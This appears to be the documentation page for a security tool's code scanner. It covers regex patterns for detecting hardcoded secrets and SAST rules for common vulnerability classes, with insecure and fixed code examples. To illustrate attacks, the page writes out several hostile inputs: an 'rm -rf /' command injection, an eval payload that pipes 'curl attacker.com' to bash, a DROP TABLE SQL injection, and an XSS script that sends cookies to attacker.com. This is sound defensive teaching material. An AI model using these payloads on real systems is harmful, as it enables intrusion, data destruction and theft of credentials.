# Code Scanning: Secrets + SAST

## How StackGuard's CodeScanner Works

The `CodeScanner` module mirrors **Wiz Code** — finding security issues directly in source files before they reach production.

It does two types of scanning:
1. **Secrets scanning** — finding hardcoded credentials
2. **SAST (Static Application Security Testing)** — finding insecure code patterns

---

## Part 1: Secrets Scanning

### Why Hardcoded Secrets Are So Dangerous

When a developer commits a secret to a Git repository:

```python
# app.py
AWS_KEY = "AKIAIOSFODNN7EXAMPLE"     # ← This is now in git history FOREVER
```

Even if you delete it in the next commit, it remains in `git log`. Public GitHub repos are actively scanned by bots looking for secrets within minutes of a push.

**Real consequences:**
- AWS key leaked → attacker spins up 1,000 crypto-mining EC2 instances → $50,000 bill
- Database password leaked → production data exfiltrated
- GitHub token leaked → attacker pushes malicious code to all your repos

### How Regex-Based Secret Detection Works

StackGuard uses **compiled regular expressions** to scan every line of every file:

```python
# From rules/secrets_patterns.py
{
    "name": "AWS Access Key ID",
    "regex": re.compile(r"(?<![A-Z0-9])(AKIA|ABIA|ACCA|ASIA)[A-Z0-9]{16}(?![A-Z0-9])"),
    "severity": "CRITICAL",
    ...
}
```

The regex `(AKIA|ABIA|ACCA|ASIA)[A-Z0-9]{16}` works because AWS access key IDs always follow this format:
- Start with `AKIA`, `ABIA`, `ACCA`, or `ASIA` (the prefix identifies the key type)
- Followed by exactly 16 uppercase alphanumeric characters

**Negative lookaheads** (`(?<![A-Z0-9])` and `(?![A-Z0-9])`) prevent false positives by ensuring the match isn't part of a longer alphanumeric string.

### Secret Types Detected

| Category | Examples |
|---|---|
| AWS | Access Key ID, Secret Access Key |
| Google | API keys, OAuth client secrets |
| GitHub | Personal Access Tokens (ghp_), OAuth tokens (gho_) |
| Slack | Bot tokens (xoxb-), User tokens (xoxp-) |
| Payments | Stripe secret keys (sk_live_) |
| Email | SendGrid API keys (SG.) |
| Crypto | Private key PEM headers |
| Generic | Passwords, API key assignments, connection strings, JWT tokens |

### False Positives

Regex-based scanning has false positives (finding something that looks like a secret but isn't). StackGuard mitigates this by:
- Using precise regex patterns with proper word boundaries
- Requiring specific prefixes (like `ghp_`, `sk_live_`, `AKIA`)
- Combining regex with context (e.g., `password =` before the value)

Professional tools like **Gitleaks**, **TruffleHog**, and **detect-secrets** take this further with entropy analysis (measuring randomness of the detected value).

---

## Part 2: SAST (Static Application Security Testing)

### What Is SAST?

SAST analyzes source code **without running it** to find security vulnerabilities. Think of it as a very smart code review looking for dangerous patterns.

### Vulnerability Classes Detected

#### Command Injection (CWE-78)
```python
# DANGEROUS: shell=True with user input
subprocess.run(f"ls {user_directory}", shell=True)
# Attacker input: "; rm -rf /"  → runs as: ls ; rm -rf /
```
StackGuard detects `subprocess.*shell=True`, `os.system()`.

**Fix:**
```python
# SAFE: No shell, list of args
subprocess.run(["ls", user_directory], shell=False)
```

#### Arbitrary Code Execution (CWE-94)
```python
# DANGEROUS: eval executes any Python expression
result = eval(user_input)
# Attacker: __import__('os').system('curl attacker.com | bash')
```
StackGuard detects `eval()`, `exec()`.

**Fix:** Use `ast.literal_eval()` for safe value parsing.

#### Insecure Deserialization (CWE-502)
```python
# DANGEROUS: pickle can execute arbitrary code during load
data = pickle.loads(user_provided_bytes)
```
A malicious pickle payload can run any Python code when loaded. This is a critical finding.

**Fix:** Never unpickle untrusted data. Use JSON instead.

#### Broken Cryptography (CWE-327)
```python
# DANGEROUS: MD5 is cryptographically broken since 1996
hashlib.md5(password.encode()).hexdigest()
```
MD5 and SHA-1 are broken — collisions can be created in seconds on modern hardware.

**Fix:** Use `hashlib.sha256()` or `hashlib.sha3_256()`. For passwords: use `bcrypt` or `argon2`.

#### SQL Injection (CWE-89)
```python
# DANGEROUS: String concatenation with user input
query = "SELECT * FROM users WHERE id = " + user_id
# Attacker: user_id = "1; DROP TABLE users;"
```
StackGuard detects SQL keywords combined with string concatenation and apparent user input variables.

**Fix:**
```python
# SAFE: Parameterized query
cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
```

#### Cross-Site Scripting (CWE-79) — JavaScript
```javascript
// DANGEROUS: innerHTML with user data
element.innerHTML = userInput;
// Attacker: <script>fetch('attacker.com?c='+document.cookie)</script>
```

---

## How the Scanner Processes Files

```
CodeScanner.scan()
    │
    ├── _scan_directory()
    │       Walk all files in target path
    │       Skip: .git, node_modules, __pycache__, .venv
    │       Filter: only files with supported extensions
    │
    └── _scan_file() [for each file]
            │
            ├── Check file size (skip >512KB)
            ├── Read file as UTF-8 text
            │
            └── For each line:
                    ├── _check_secrets()    → apply all 18 secret regexes
                    └── _check_code_patterns() → apply language-specific SAST rules
```

### Performance Note
Scanning 10,000 files takes a few seconds on a modern machine. Pre-compiling all regexes (`re.compile()`) happens once at import time, so each line-level check is very fast.

---

## The Finding Object

Every match creates a `Finding` object:

```python
Finding(
    scanner="CodeScanner",
    finding_type="secret",         # or "insecure_code"
    name="AWS Access Key ID",
    severity="CRITICAL",
    file_path="/app/config.py",
    line_number=42,
    line_content='AWS_KEY = "AKIA..."',
    description="Hardcoded AWS Access Key ID...",
    remediation="Rotate key. Use environment variables.",
    cwe="CWE-798",
    matched_value="AKIAIO****",    # Automatically redacted
)
```

Note: Matched secret values are **automatically redacted** before storing (only first 25% shown). This prevents the scanner report itself from becoming a credential leak.

---

## Adding Your Own Secret Patterns

Edit `rules/secrets_patterns.py`:

```python
{
    "name": "HackerOne API Key",
    "regex": re.compile(r"hackerone_[a-zA-Z0-9]{40}"),
    "severity": "HIGH",
    "description": "HackerOne API key found. Can access vulnerability reports.",
    "remediation": "Revoke at hackerone.com/settings. Use environment variables.",
    "cwe": "CWE-798",
}
```

---

## Further Reading

- [OWASP Top 10](https://owasp.org/www-project-top-ten/) — The 10 most critical web application security risks
- [CWE Database](https://cwe.mitre.org/) — Common Weakness Enumeration catalog
- [Gitleaks](https://github.com/gitleaks/gitleaks) — Production-grade secrets scanner
- [Semgrep](https://semgrep.dev) — Advanced SAST with a huge rule library
- [Bandit](https://github.com/PyCQA/bandit) — Python-specific SAST
